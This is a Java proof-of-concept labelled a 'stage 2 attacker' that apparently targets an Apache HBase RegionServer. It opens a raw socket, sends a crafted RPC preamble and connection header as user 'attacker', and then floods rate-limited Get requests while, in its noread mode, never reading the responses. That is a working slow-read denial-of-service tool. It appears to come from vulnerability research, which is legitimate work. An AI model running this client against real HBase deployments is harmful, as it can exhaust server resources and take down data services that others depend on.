// U5 stage 2 attacker (§2.5). In package o.a.h.h.ipc only to call the stock client's own frame writer
// IPCUtil.write (package-private). A plain java.net.Socket; frames built with the stock client's protobuf builders.
//
// java org.apache.hadoop.hbase.ipc.StallClient --host H --port P --region-file F --row row-000000|big-000000
//      --rate R --n N --mode noread|read [--pause-at n1,n2 --pause-s S] [--hold S] [--close-file PATH] [--log-every K]
//
// noread: the program never reads the socket. read: a reader thread reads every response (4-byte length + body),
// decodes the first one, counts exception responses by class, and the client closes once N responses were read.
// After the last frame (or a write error) the client holds `--hold` seconds or until --close-file exists, then closes.
// A watchdog closes the socket as soon as --close-file exists (this also ends a blocked write).
package org.apache.hadoop.hbase.ipc;

import java.io.*;
import java.net.*;
import java.util.*;
import java.util.concurrent.atomic.*;
import org.apache.hadoop.hbase.HConstants;
import org.apache.hadoop.hbase.client.Get;
import org.apache.hadoop.hbase.shaded.protobuf.ProtobufUtil;
import org.apache.hadoop.hbase.shaded.protobuf.RequestConverter;
import org.apache.hadoop.hbase.shaded.protobuf.generated.ClientProtos.GetRequest;
import org.apache.hadoop.hbase.shaded.protobuf.generated.ClientProtos.GetResponse;
import org.apache.hadoop.hbase.shaded.protobuf.generated.RPCProtos.ConnectionHeader;
import org.apache.hadoop.hbase.shaded.protobuf.generated.RPCProtos.RequestHeader;
import org.apache.hadoop.hbase.shaded.protobuf.generated.RPCProtos.ResponseHeader;
import org.apache.hadoop.hbase.shaded.protobuf.generated.RPCProtos.UserInformation;
import org.apache.hadoop.hbase.util.Bytes;

public class StallClient {
  static PrintStream LOG = System.out;
  static synchronized void log(String s) { LOG.println(System.currentTimeMillis() + " " + s); LOG.flush(); }

  public static void main(String[] args) throws Exception {
    Map<String, String> o = new HashMap<>();
    for (int i = 0; i + 1 < args.length; i += 2) o.put(args[i].replaceFirst("^--", ""), args[i + 1]);
    String host = o.get("host"); int port = Integer.parseInt(o.getOrDefault("port", "16020"));
    BufferedReader rf = new BufferedReader(new FileReader(o.get("region-file")));
    byte[] region = Bytes.toBytesBinary(rf.readLine().trim()); rf.close();
    String row = o.getOrDefault("row", "row-000000");
    final int rate = Integer.parseInt(o.getOrDefault("rate", "2000"));
    final int n = Integer.parseInt(o.getOrDefault("n", "1000"));
    final String mode = o.getOrDefault("mode", "noread");
    final int logEvery = Integer.parseInt(o.getOrDefault("log-every", row.startsWith("big") ? "100" : "1000"));
    final long holdS = Long.parseLong(o.getOrDefault("hold", "0"));
    final String closeFile = o.get("close-file");
    final long pauseS = Long.parseLong(o.getOrDefault("pause-s", "0"));
    TreeSet<Integer> pauses = new TreeSet<>();
    if (o.containsKey("pause-at")) for (String p : o.get("pause-at").split(",")) pauses.add(Integer.parseInt(p.trim()));

    final Socket s = new Socket();
    s.setReceiveBufferSize(4096);
    s.setTcpNoDelay(true);
    s.connect(new InetSocketAddress(host, port), 10000);
    log("CONNECTED local=" + s.getLocalSocketAddress() + " remote=" + s.getRemoteSocketAddress() + " rcvbuf="
      + s.getReceiveBufferSize() + " sndbuf=" + s.getSendBufferSize() + " mode=" + mode + " row=" + row + " rate="
      + rate + " n=" + n);
    final AtomicBoolean closed = new AtomicBoolean(false);
    if (closeFile != null) {
      Thread w = new Thread(() -> {
        try {
          while (!new File(closeFile).exists()) Thread.sleep(200);
          log("CLOSE-FILE seen; closing socket");
          closed.set(true); s.close();
        } catch (Exception e) { /* ignore */ }
      }, "watchdog");
      w.setDaemon(true); w.start();
    }
    OutputStream out = new BufferedOutputStream(s.getOutputStream(), 65536);
    // preamble: 'HBas' + version 0 + auth code 80 (SIMPLE)
    byte[] pre = new byte[6];
    System.arraycopy(HConstants.RPC_HEADER, 0, pre, 0, 4);
    pre[4] = HConstants.RPC_CURRENT_VERSION; pre[5] = (byte) 80;
    out.write(pre);
    ConnectionHeader ch = ConnectionHeader.newBuilder()
      .setUserInfo(UserInformation.newBuilder().setEffectiveUser("attacker").build())
      .setServiceName("ClientService")
      .setCellBlockCodecClass("org.apache.hadoop.hbase.codec.KeyValueCodec")
      .setVersionInfo(ProtobufUtil.getVersionInfo()).build();
    DataOutputStream dos = new DataOutputStream(out);
    dos.writeInt(ch.getSerializedSize()); ch.writeTo(dos); dos.flush();
    log("HEADER-SENT bytes=" + (6 + 4 + ch.getSerializedSize()) + " version=" + ch.getVersionInfo().getVersion());

    final AtomicLong readFrames = new AtomicLong(), readBytes = new AtomicLong(), exc = new AtomicLong();
    final Map<String, Long> excByClass = new TreeMap<>();
    Thread reader = null;
    if (mode.equals("read")) {
      final DataInputStream in = new DataInputStream(new BufferedInputStream(s.getInputStream(), 1 << 20));
      reader = new Thread(() -> {
        try {
          while (readFrames.get() < n) {
            int len = in.readInt();
            byte[] body = new byte[len]; in.readFully(body);
            long k = readFrames.incrementAndGet(); readBytes.addAndGet(4 + len);
            ByteArrayInputStream bi = new ByteArrayInputStream(body);
            ResponseHeader rh = ResponseHeader.parseDelimitedFrom(bi);
            if (rh.hasException()) {
              exc.incrementAndGet();
              synchronized (excByClass) { excByClass.merge(rh.getException().getExceptionClassName(), 1L, Long::sum); }
              if (exc.get() <= 3) log("EXCEPTION-RESPONSE call=" + rh.getCallId() + " " + rh.getException().getExceptionClassName()
                + " " + rh.getException().getStackTrace().split("\n")[0]);
            }
            if (k == 1) {
              GetResponse gr = rh.hasException() ? null : GetResponse.parseDelimitedFrom(bi);
              int cbLen = rh.hasCellBlockMeta() ? rh.getCellBlockMeta().getLength() : -1;
              int rest = bi.available();
              int cells = -1, vlen = -1;
              if (cbLen > 0 && rest >= cbLen) {
                // KeyValueCodec: 4-byte KV length, then KeyValue (4 keylen, 4 vallen, key, value)
                byte[] cb = new byte[rest]; bi.read(cb);
                int off = 0; cells = 0;
                while (off + 4 <= cbLen) { int kvl = Bytes.toInt(cb, off); if (cells == 0) vlen = Bytes.toInt(cb, off + 8);
                  off += 4 + kvl; cells++; }
              }
              log("FIRST-RESPONSE frame=" + (4 + len) + " call=" + rh.getCallId() + " exception=" + rh.hasException()
                + " cellBlockMetaLength=" + cbLen + " associatedCellCount="
                + (gr != null && gr.hasResult() ? gr.getResult().getAssociatedCellCount() : -1) + " cells=" + cells
                + " valueLength=" + vlen);
            }
            if (k % logEvery == 0) log("READ " + k + " bytes=" + readBytes.get());
          }
          log("READ-DONE " + readFrames.get() + " bytes=" + readBytes.get() + " exceptions=" + exc.get() + " " + excByClass);
        } catch (Exception e) {
          log("READ-ERROR after " + readFrames.get() + ": " + e);
        }
      }, "reader");
      reader.start();
    }

    RequestHeader.Builder hb = RequestHeader.newBuilder().setMethodName("Get").setRequestParam(true);
    GetRequest gr = RequestConverter.buildGetRequest(region, new Get(Bytes.toBytes(row)));
    int frameSize = 4 + IPCUtil.getTotalSizeWhenWrittenDelimited(hb.setCallId(1).build(), gr);
    log("FRAME-SIZE call1=" + frameSize + " (GetRequest " + gr.getSerializedSize() + " B)");

    long t0 = System.currentTimeMillis();
    log("SEND-START");
    int sent = 0; boolean err = false;
    double perSlice = rate / 100.0; double credit = 0;
    long sliceStart = System.nanoTime();
    try {
      while (sent < n) {
        credit += perSlice;
        int k = (int) credit; credit -= k;
        for (int j = 0; j < k && sent < n; j++) {
          int id = sent + 1;
          IPCUtil.write(out, hb.setCallId(id).build(), gr, null);  // flushes the buffered stream
          sent++;
          if (sent % logEvery == 0) log("SENT " + sent);
          if (pauses.contains(sent)) {
            log("PAUSE-START at " + sent);
            Thread.sleep(pauseS * 1000);
            log("PAUSE-END at " + sent);
            sliceStart = System.nanoTime();
          }
        }
        sliceStart += 10_000_000L;
        long sl = sliceStart - System.nanoTime();
        if (sl > 0) Thread.sleep(sl / 1_000_000L, (int) (sl % 1_000_000L));
      }
      log("SEND-DONE sent=" + sent + " elapsed_ms=" + (System.currentTimeMillis() - t0));
    } catch (IOException e) {
      err = true;
      log("WRITE-ERROR after sent=" + sent + " closedByUs=" + closed.get() + ": " + e);
    }
    if (mode.equals("read") && reader != null && !closed.get()) {
      reader.join(holdS * 1000 + 1);
      log("READER-END read=" + readFrames.get() + " alive=" + reader.isAlive());
    } else if (!closed.get()) {
      log("HOLD-START " + holdS + " s");
      long end = System.currentTimeMillis() + holdS * 1000;
      while (System.currentTimeMillis() < end && !closed.get()) Thread.sleep(200);
      log("HOLD-END");
    }
    if (!closed.get()) { s.close(); }
    log("CLOSED sent=" + sent + " read=" + readFrames.get() + " writeError=" + err);
    System.exit(0);
  }
}
